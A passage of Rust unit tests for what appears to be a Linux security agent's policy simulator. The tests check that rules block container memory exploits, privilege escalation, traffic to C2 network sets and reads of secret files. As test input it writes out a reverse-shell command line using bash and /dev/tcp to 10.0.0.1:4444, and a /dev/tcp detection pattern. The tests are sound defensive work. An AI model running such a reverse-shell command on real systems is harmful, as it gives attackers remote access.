        let py_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 705,
            binary_path: "/usr/bin/python3".into(),
            args: "-c import socket".into(),
            ..Default::default()
        });
        assert_eq!(py_res.ret_errno, 0);
        assert_eq!(
            abi::c_bytes_to_str(&py_res.audit_event.unwrap().rule_id),
            "audit-python-c-prefix"
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 706,
                binary_path: "/usr/bin/id".into(),
                args: "--root-probe".into(),
                ..Default::default()
            })
            .ret_errno,
            -1
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 707,
                binary_path: "/usr/bin/id".into(),
                args: "--root-probe-extra".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
    }

    #[test]
    fn memory_exec_and_cred_escalate_hooks_simulate_and_map_to_ocsf_1007() {
        let policy = LsmPolicy {
            version: 22,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                PolicyRule {
                    id: "block-container-wx".into(),
                    ioa_id: Some("IOA-MEM-WX".into()),
                    hook: HookPoint::MemoryExec,
                    selectors: vec![RuleSelector {
                        match_process: Some(ProcessPredicate {
                            in_container: Some(true),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-nginx-wx".into(),
                    ioa_id: None,
                    hook: HookPoint::MemoryExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/sbin/nginx".into()],
                            follow_children: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-container-setuid-esc".into(),
                    ioa_id: Some("IOA-CRED-ESC".into()),
                    hook: HookPoint::CredEscalate,
                    selectors: vec![RuleSelector {
                        match_process: Some(ProcessPredicate {
                            in_container: Some(true),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Sigkill,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 宿主机 Java JIT 进程匿名 W->X 放行（不在容器、非 nginx）
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_MEMORY_EXEC,
                pid: 800,
                binary_path: "/usr/bin/java".into(),
                in_container: false,
                ..Default::default()
            })
            .ret_errno,
            0
        );

        // 容器内匿名 W->X 命中拦截 + SIGKILL，OCSF class_uid=1007, lsm_hook="memory_exec"
        let mem_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_MEMORY_EXEC,
            pid: 801,
            comm: "implant".into(),
            binary_path: "/app/worker".into(),
            in_container: true,
            ..Default::default()
        });
        assert_eq!(mem_res.ret_errno, -13);
        assert!(mem_res.sigkilled);
        let mem_agent_ev = audit_to_agent_event(
            "agent-1",
            &mem_res.audit_event.unwrap(),
            ProtectionMode::Enforcing,
            sim.rule_ioas(),
        );
        assert_eq!(mem_agent_ev.class_uid, 1007);
        assert_eq!(
            mem_agent_ev.attributes.get("lsm_hook").unwrap(),
            "memory_exec"
        );

        // 宿主机 nginx 匿名 W->X 命中 Override（不发 SIGKILL）
        let nginx_wx = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_MEMORY_EXEC,
            pid: 802,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: false,
            ..Default::default()
        });
        assert_eq!(nginx_wx.ret_errno, -1);
        assert!(!nginx_wx.sigkilled);

        // 容器内非授权提权 CredEscalate 拦截 + OCSF class_uid=1007, lsm_hook="cred_escalate"
        let cred_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_CRED_ESCALATE,
            pid: 803,
            uid: 1000,
            comm: "exploit".into(),
            binary_path: "/tmp/pwn".into(),
            in_container: true,
            ..Default::default()
        });
        assert_eq!(cred_res.ret_errno, -1);
        assert!(cred_res.sigkilled);
        let cred_agent_ev = audit_to_agent_event(
            "agent-1",
            &cred_res.audit_event.unwrap(),
            ProtectionMode::Enforcing,
            sim.rule_ioas(),
        );
        assert_eq!(cred_agent_ev.class_uid, 1007);
        assert_eq!(
            cred_agent_ev.attributes.get("lsm_hook").unwrap(),
            "cred_escalate"
        );
        assert_eq!(
            cred_agent_ev.attributes.get("ioa_id").unwrap(),
            "IOA-CRED-ESC"
        );
    }

    #[test]
    fn socket_sendmsg_unwraps_ipv4_mapped_ipv6_and_maps_to_ocsf_4001() {
        let policy = LsmPolicy {
            version: 23,
            mode: ProtectionMode::Enforcing,
            rules: vec![PolicyRule {
                id: "block-udp-c2-sendmsg".into(),
                ioa_id: Some("IOA-UDP-C2".into()),
                hook: HookPoint::SocketSendmsg,
                selectors: vec![RuleSelector {
                    match_network: Some(NetworkPredicate {
                        cidrs: vec!["198.51.100.0/24".into()],
                        negate_cidrs: false,
                        ports: vec![PortRange { min: 443, max: 443 }],
                        protocol: Some(NetProto::Udp),
                    }),
                    ..Default::default()
                }],
                action: RuleAction {
                    kind: ActionKind::Override,
                    errno: Some(-1),
                    update_state: None,
                },
            }],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 通过双栈 AF_INET6 发送至 ::ffff:198.51.100.10:443 -> 自动解包为 IPv4 198.51.100.10 并命中 198.51.100.0/24！
        let res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_SENDMSG,
            pid: 900,
            comm: "quic-implant".into(),
            binary_path: "/tmp/quic".into(),
            remote_ip: Some("::ffff:198.51.100.10".parse().unwrap()),
            remote_port: 443,
            remote_proto: abi::IPPROTO_UDP_VAL,
            ..Default::default()
        });
        assert_eq!(res.ret_errno, -1);
        let ev = res
            .audit_event
            .expect("socket_sendmsg 阻断必须产出审计事件");
        assert_eq!(ev.remote_family, abi::AF_INET_VAL);
        let agent_ev =
            audit_to_agent_event("agent-1", &ev, ProtectionMode::Enforcing, sim.rule_ioas());
        assert_eq!(agent_ev.class_uid, 4001);
        assert_eq!(
            agent_ev.attributes.get("lsm_hook").unwrap(),
            "socket_sendmsg"
        );
        assert_eq!(agent_ev.conn_tuple, "198.51.100.10:443");

        // 网段外 IPv4-mapped IPv6 地址放行
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_SENDMSG,
                pid: 900,
                remote_ip: Some("::ffff:198.51.101.10".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_UDP_VAL,
                ..Default::default()
            })
            .ret_errno,
            0
        );
    }

    #[test]
    fn high_scale_2048_network_and_path_sets_compile_swap_and_simulate() {
        let mut net_cidrs = Vec::with_capacity(2048);
        for i in 0..1024u32 {
            let b2 = (i / 256) as u8;
            let b3 = (i % 256) as u8;
            net_cidrs.push(format!("198.{}.{}.0/24", 18 + b2, b3));
        }
        for i in 0..1024u32 {
            net_cidrs.push(format!("2001:db8:{:x}::/48", i));
        }
        let mut sensitive_paths = Vec::with_capacity(2048);
        for i in 0..2048usize {
            sensitive_paths.push(format!("/opt/vault/secrets/key-{i:04}.pem"));
        }

        let mut network_sets = BTreeMap::new();
        network_sets.insert("c2_iocs".into(), net_cidrs);
        let mut path_sets = BTreeMap::new();
        path_sets.insert("vault_keys".into(), sensitive_paths);

        let policy = LsmPolicy {
            version: 24,
            mode: ProtectionMode::Enforcing,
            network_sets,
            path_sets,
            rules: vec![
                PolicyRule {
                    id: "block-c2-net-set".into(),
                    ioa_id: Some("IOA-IOC-NET".into()),
                    hook: HookPoint::SocketSendmsg,
                    selectors: vec![RuleSelector {
                        match_network_set: Some(SetPredicate {
                            set: "c2_iocs".into(),
                            negate: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "block-vault-path-set".into(),
                    ioa_id: Some("IOA-VAULT-READ".into()),
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_path_set: Some(SetPredicate {
                            set: "vault_keys".into(),
                            negate: false,
                        }),
                        match_process: Some(ProcessPredicate {
                            in_container: Some(true),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let compiled =
            compile(&policy).expect("2,048 条 networkSets + 2,048 条 pathSets 应编译通过");
        assert_eq!(compiled.net_sets.len(), 2048);
        assert_eq!(compiled.path_sets.len(), 2048);

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compiled);

        // 命中 IPv4 集合中第 1023 条（198.21.255.0/24），且走双栈 ::ffff:198.21.255.77 同样命中
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_SENDMSG,
                pid: 1200,
                remote_ip: Some("::ffff:198.21.255.77".parse().unwrap()),
                remote_port: 53,
                remote_proto: abi::IPPROTO_UDP_VAL,
                ..Default::default()
            })
            .ret_errno,
            -1
        );

        // 命中 IPv6 集合中第 2047 条（2001:db8:3ff::/48）
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_SENDMSG,
                pid: 1201,
                remote_ip: Some("2001:db8:3ff::cafe".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_UDP_VAL,
                ..Default::default()
            })
            .ret_errno,
            -1
        );

        // 未命中集合的 IPv4/IPv6 放行
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_SENDMSG,
                pid: 1202,
                remote_ip: Some("203.0.113.10".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_UDP_VAL,
                ..Default::default()
            })
            .ret_errno,
            0
        );

        // 命中 pathSets 第 2047 条精确路径 -> 拦截；邻近未收录路径 -> 放行
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 1203,
                target_path: "/opt/vault/secrets/key-2047.pem".into(),
                access_ops: abi::ACC_READ,
                in_container: true,
                ..Default::default()
            })
            .ret_errno,
            -13
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 1203,
                target_path: "/opt/vault/secrets/key-2048.pem".into(),
                access_ops: abi::ACC_READ,
                in_container: true,
                ..Default::default()
            })
            .ret_errno,
            0
        );
    }

    #[test]
    fn blocked_exec_does_not_overwrite_existing_process_binary_identity() {
        let policy = LsmPolicy {
            version: 25,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                PolicyRule {
                    id: "deny-evil-exec".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/tmp/evil".into()],
                            follow_children: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-1),
                        update_state: None,
                    },
                },
                PolicyRule {
                    id: "deny-worker-secret".into(),
                    ioa_id: None,
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/opt/app/worker".into()],
                            follow_children: false,
                        }),
                        match_paths: Some(PathPredicate {
                            operator: StringOp::In,
                            values: vec!["/etc/secret".into()],
                            operations: vec![FileOp::Read],
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 进程 1500 先合法执行 /opt/app/worker
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 1500,
                binary_path: "/opt/app/worker".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        // 试图 execve("/tmp/evil") 被拦截：不得用 "/tmp/evil" 覆盖原身份 "/opt/app/worker"
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 1500,
                binary_path: "/tmp/evil".into(),
                ..Default::default()
            })
            .ret_errno,
            -1
        );
        // 后续 open("/etc/secret") 仍精确匹配原身份 "/opt/app/worker" 并被阻断
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 1500,
                target_path: "/etc/secret".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13
        );
    }

    #[test]
    fn strict_zero_toctou_committed_creds_matrix_and_suid_semantics() {
        let actions = [ActionKind::Post, ActionKind::Override, ActionKind::Sigkill];
        let modes = [
            ProtectionMode::ObserveOnly,
            ProtectionMode::Compatible,
            ProtectionMode::Enforcing,
        ];

        for action_kind in actions {
            for mode in modes {
                let policy = LsmPolicy {
                    version: 30,
                    mode,
                    rules: vec![PolicyRule {
                        id: "strict-suid-args".into(),
                        ioa_id: Some("IOA-ZERO-TOCTOU".into()),
                        hook: HookPoint::ProcessExec,
                        selectors: vec![RuleSelector {
                            match_binaries: Some(BinaryPredicate {
                                operator: StringOp::In,
                                values: vec!["/usr/bin/sudo".into()],
                                follow_children: false,
                            }),
                            match_args: Some(ArgsPredicate {
                                operator: StringOp::Contains,
                                values: vec!["/dev/tcp/".into()],
                                strict_zero_toctou: true,
                            }),
                            match_process: Some(ProcessPredicate {
                                suid_or_sgid: Some(true),
                                ..Default::default()
                            }),
                            ..Default::default()
                        }],
                        action: RuleAction {
                            kind: action_kind,
                            errno: Some(-1),
                            update_state: None,
                        },
                    }],
                    ..Default::default()
                };

                let mut sim = PolicySimulator::new(9999);
                sim.swap_policy(&compile(&policy).unwrap());

                // 非 SUID 进程不命中 suid_or_sgid=true 的阶段二规则
                let non_suid = sim.evaluate_committed_creds(&SimCall {
                    hook_id: abi::HOOK_PROCESS_EXEC,
                    pid: 2100,
                    binary_path: "/usr/bin/sudo".into(),
                    args: "-c bash -i >& /dev/tcp/10.0.0.1/4444".into(),
                    is_suid: false,
                    ..Default::default()
                });
                assert!(!non_suid.sigkilled);
                assert!(non_suid.audit_event.is_none());

                // SUID 进程命中阶段二规则：核验 {Post, Override, Sigkill} × {ObserveOnly, Compatible, Enforcing}
                let out = sim.evaluate_committed_creds(&SimCall {
                    hook_id: abi::HOOK_PROCESS_EXEC,
                    pid: 2101,
                    binary_path: "/usr/bin/sudo".into(),
                    args: "-c bash -i >& /dev/tcp/10.0.0.1/4444".into(),
                    is_suid: true,
                    ..Default::default()
                });
                assert_eq!(out.ret_errno, 0, "bprm_committed_creds 恒返回 0");
                let ev = out.audit_event.expect("阶段二命中必须产生审计事件");
                assert_ne!(ev.action_taken & abi::ACT_STRICT_ZERO_TOCTOU, 0);

                match (action_kind, mode) {
                    (ActionKind::Post, _) => {
                        assert!(!out.sigkilled, "Post 规则在 {mode:?} 下绝不能杀进程");
                        assert_eq!(action_label(ev.action_taken), "audit");
                        assert_eq!(ev.errno_ret, 0);
                    }
                    (
                        ActionKind::Override | ActionKind::Sigkill,
                        ProtectionMode::ObserveOnly | ProtectionMode::Compatible,
                    ) => {
                        assert!(
                            !out.sigkilled,
                            "{action_kind:?} 在 {mode:?} 下绝不能发送 SIGKILL"
                        );
                        assert_eq!(action_label(ev.action_taken), "would_block");
                    }
                    (ActionKind::Override | ActionKind::Sigkill, ProtectionMode::Enforcing) => {
                        assert!(
                            out.sigkilled,
                            "{action_kind:?} 在 Enforcing 下应发送 SIGKILL"
                        );
                        assert_eq!(action_label(ev.action_taken), "sigkill");
                    }
                    (_, ProtectionMode::Disabled) => unreachable!(),
                }
            }
        }
    }

    #[test]
    fn ipv6_egress_cannot_bypass_ipv4_negate_cidrs_and_v4_mapped_cidr_matches() {
        let mut sim = PolicySimulator::new(9999);
        let compiled = compile(&multi_stage_policy(ProtectionMode::Enforcing, 31)).unwrap();
        sim.swap_policy(&compiled);

        // 先构造被染色的容器内子进程（state=1）
        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 3100,
            ppid: 1,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: true,
            ..Default::default()
        });
        sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 3101,
            ppid: 3100,
            binary_path: "/bin/sh".into(),
            in_container: true,
            ..Default::default()
        });

        // 1. 内网 IPv4 与双栈 ::ffff:10.x.x.x 位于 10.0.0.0/8 白名单内 -> 放行
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_CONNECT,
                pid: 3101,
                ppid: 3100,
                in_container: true,
                remote_ip: Some("10.1.2.3".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_TCP_VAL,
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_CONNECT,
                pid: 3101,
                ppid: 3100,
                in_container: true,
                remote_ip: Some("::ffff:10.1.2.3".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_TCP_VAL,
                ..Default::default()
            })
            .ret_errno,
            0
        );

        // 2. 纯 IPv6 外连 2001:db8::cafe 对 negateCidrs=["10.0.0.0/8"] 视为“不在白名单网段内” -> 必须阻断 + SIGKILL！
        let v6_res = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_SOCKET_CONNECT,
            pid: 3101,
            ppid: 3100,
            in_container: true,
            remote_ip: Some("2001:db8::cafe".parse().unwrap()),
            remote_port: 443,
            remote_proto: abi::IPPROTO_TCP_VAL,
            ..Default::default()
        });
        assert_eq!(
            v6_res.ret_errno, -1,
            "IPv6 外连绝不能绕过 IPv4 negateCidrs 白名单规则"
        );
        assert!(v6_res.sigkilled);

        // 3. 规则配置 IPv4-mapped IPv6 CIDR (::ffff:198.51.100.0/120) 经编译器归一化为 IPv4 后，
        // 同时精确命中原生 IPv4 与双栈 ::ffff:198.51.100.x 连接
        let v4_mapped_policy = LsmPolicy {
            version: 32,
            mode: ProtectionMode::Enforcing,
            rules: vec![PolicyRule {
                id: "block-mapped-c2".into(),
                ioa_id: None,
                hook: HookPoint::SocketConnect,
                selectors: vec![RuleSelector {
                    match_network: Some(NetworkPredicate {
                        cidrs: vec!["::ffff:198.51.100.0/120".into()],
                        negate_cidrs: false,
                        ports: vec![PortRange { min: 443, max: 443 }],
                        protocol: Some(NetProto::Tcp),
                    }),
                    ..Default::default()
                }],
                action: RuleAction {
                    kind: ActionKind::Override,
                    errno: Some(-1),
                    update_state: None,
                },
            }],
            ..Default::default()
        };
        let mut sim2 = PolicySimulator::new(9999);
        sim2.swap_policy(&compile(&v4_mapped_policy).unwrap());
        assert_eq!(
            sim2.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_CONNECT,
                pid: 3200,
                remote_ip: Some("198.51.100.9".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_TCP_VAL,
                ..Default::default()
            })
            .ret_errno,
            -1
        );
        assert_eq!(
            sim2.evaluate(&SimCall {
                hook_id: abi::HOOK_SOCKET_CONNECT,
                pid: 3200,
                remote_ip: Some("::ffff:198.51.100.9".parse().unwrap()),
                remote_port: 443,
                remote_proto: abi::IPPROTO_TCP_VAL,
                ..Default::default()
            })
            .ret_errno,
            -1
        );
    }

    #[test]
    fn follow_children_controls_state_inheritance_matching_kernel_task_alloc() {
        let policy = LsmPolicy {
            version: 33,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                PolicyRule {
                    id: "taint-isolated-parent".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/opt/app/isolated-parent".into()],
                            follow_children: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Set(11)),
                    },
                },
                PolicyRule {
                    id: "taint-tracked-parent".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/opt/app/tracked-parent".into()],
                            follow_children: true,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: Some(StateMutation::Set(11)),
                    },
                },
                PolicyRule {
                    id: "deny-tainted-secret-read".into(),
                    ioa_id: None,
                    hook: HookPoint::FileOpen,
                    selectors: vec![RuleSelector {
                        match_paths: Some(PathPredicate {
                            operator: StringOp::In,
                            values: vec!["/etc/app/secret.token".into()],
                            operations: vec![FileOp::Read],
                        }),
                        match_process: Some(ProcessPredicate {
                            match_state: Some(StatePredicate {
                                operator: StateMatchOp::Equal,
                                value: 11,
                            }),
                            ..Default::default()
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Override,
                        errno: Some(-13),
                        update_state: None,
                    },
                },
            ],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 1. follow_children == false：父进程自身获得染色状态 11，但派生子进程（fork 未 exec 与 exec 后）均不继承
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 4001,
                ppid: 1,
                binary_path: "/opt/app/isolated-parent".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4001,
                ppid: 1,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13,
            "父进程自身应持有 state=11 并被阻断"
        );
        // fork 后尚未 exec 的子进程不继承 state=11
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4002,
                ppid: 4001,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            0,
            "follow_children=false 时 fork 子进程不得继承父进程染色状态"
        );
        // exec 后的子进程同样不继承 state=11
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 4003,
                ppid: 4001,
                binary_path: "/usr/bin/cat".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4003,
                ppid: 4001,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            0,
            "follow_children=false 时 exec 子进程不得继承父进程染色状态"
        );

        // 2. follow_children == true：父进程、派生子进程（fork 与 exec 后）及孙进程均继承 state=11
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 4010,
                ppid: 1,
                binary_path: "/opt/app/tracked-parent".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4010,
                ppid: 1,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13
        );
        // fork 未 exec 子进程继承 state=11
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4011,
                ppid: 4010,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13,
            "follow_children=true 时 fork 子进程必须继承染色状态"
        );
        // exec 后子进程与孙进程均持续继承 state=11
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_PROCESS_EXEC,
                pid: 4012,
                ppid: 4010,
                binary_path: "/usr/bin/cat".into(),
                ..Default::default()
            })
            .ret_errno,
            0
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4012,
                ppid: 4010,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13,
            "follow_children=true 时 exec 子进程必须继承染色状态"
        );
        assert_eq!(
            sim.evaluate(&SimCall {
                hook_id: abi::HOOK_FILE_OPEN,
                pid: 4013,
                ppid: 4012,
                target_path: "/etc/app/secret.token".into(),
                access_ops: abi::ACC_READ,
                ..Default::default()
            })
            .ret_errno,
            -13,
            "follow_children=true 时孙进程也必须继承染色状态"
        );
    }

    #[test]
    fn parent_in_container_distinguishes_container_pid1_from_container_child() {
        let policy = LsmPolicy {
            version: 34,
            mode: ProtectionMode::Enforcing,
            rules: vec![PolicyRule {
                id: "deny-ctr-child-shell".into(),
                ioa_id: Some("IOA-CTR-SHELL".into()),
                hook: HookPoint::ProcessExec,
                selectors: vec![RuleSelector {
                    match_binaries: Some(BinaryPredicate {
                        operator: StringOp::In,
                        values: vec!["/bin/sh".into()],
                        follow_children: false,
                    }),
                    match_process: Some(ProcessPredicate {
                        in_container: Some(true),
                        parent_in_container: Some(true),
                        ..Default::default()
                    }),
                    ..Default::default()
                }],
                action: RuleAction {
                    kind: ActionKind::Override,
                    errno: Some(-1),
                    update_state: None,
                },
            }],
            ..Default::default()
        };

        let mut sim = PolicySimulator::new(9999);
        sim.swap_policy(&compile(&policy).unwrap());

        // 容器 PID 1（由宿主机 containerd-shim 派生：in_container=true, parent_in_container=false）不匹配 -> 放行
        let ctr_pid1 = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 5001,
            ppid: 500,
            binary_path: "/bin/sh".into(),
            in_container: true,
            parent_in_container: false,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(ctr_pid1.ret_errno, 0);
        assert!(ctr_pid1.audit_event.is_none());

        // 容器内业务进程派生的子进程 /bin/sh（in_container=true, parent_in_container=true）精确匹配 -> 拦截
        let ctr_child = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 5002,
            ppid: 5001,
            binary_path: "/bin/sh".into(),
            in_container: true,
            parent_in_container: true,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(ctr_child.ret_errno, -1);
        assert_eq!(
            abi::c_bytes_to_str(&ctr_child.audit_event.unwrap().rule_id),
            "deny-ctr-child-shell"
        );

        // 宿主机进程（in_container=false, parent_in_container=false）不匹配 -> 放行
        let host_sh = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 5003,
            ppid: 1,
            binary_path: "/bin/sh".into(),
            in_container: false,
            parent_in_container: false,
            access_ops: abi::ACC_EXEC,
            ..Default::default()
        });
        assert_eq!(host_sh.ret_errno, 0);
        assert!(host_sh.audit_event.is_none());

        // 验证 parentInContainer: false 对称语义（仅匹配宿主机父进程派生入容器的入口进程）
        let entry_only_policy = LsmPolicy {
            version: 35,
            mode: ProtectionMode::Enforcing,
            rules: vec![PolicyRule {
                id: "audit-ctr-entry".into(),
                ioa_id: None,
                hook: HookPoint::ProcessExec,
                selectors: vec![RuleSelector {
                    match_process: Some(ProcessPredicate {
                        in_container: Some(true),
                        parent_in_container: Some(false),
                        ..Default::default()
                    }),
                    ..Default::default()
                }],
                action: RuleAction {
                    kind: ActionKind::Post,
                    errno: None,
                    update_state: None,
                },
            }],
            ..Default::default()
        };
        sim.swap_policy(&compile(&entry_only_policy).unwrap());
        let entry_hit = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 5010,
            ppid: 500,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: true,
            parent_in_container: false,
            ..Default::default()
        });
        assert_eq!(
            abi::c_bytes_to_str(&entry_hit.audit_event.unwrap().rule_id),
            "audit-ctr-entry"
        );
        let child_miss = sim.evaluate(&SimCall {
            hook_id: abi::HOOK_PROCESS_EXEC,
            pid: 5011,
            ppid: 5010,
            binary_path: "/usr/sbin/nginx".into(),
            in_container: true,
            parent_in_container: true,
            ..Default::default()
        });
        assert!(child_miss.audit_event.is_none());
    }

    #[test]
    fn evaluate_committed_creds_skips_leading_non_strict_rule_and_enforces_following_strict_rule() {
        let policy = LsmPolicy {
            version: 36,
            mode: ProtectionMode::Enforcing,
            rules: vec![
                // 前置非 strictZeroToctou 规则（同样匹配 /usr/bin/python3，但无 strictZeroToctou）
                PolicyRule {
                    id: "leading-audit-python".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/python3".into()],
                            follow_children: false,
                        }),
                        ..Default::default()
                    }],
                    action: RuleAction {
                        kind: ActionKind::Post,
                        errno: None,
                        update_state: None,
                    },
                },
                // 紧随其后的非 strictZeroToctou matchArgs 规则（也不应在阶段二短路）
                PolicyRule {
                    id: "leading-non-strict-args".into(),
                    ioa_id: None,
                    hook: HookPoint::ProcessExec,
                    selectors: vec![RuleSelector {
                        match_binaries: Some(BinaryPredicate {
                            operator: StringOp::In,
                            values: vec!["/usr/bin/python3".into()],
                            follow_children: false,
                        }),
                        match_args: Some(ArgsPredicate {
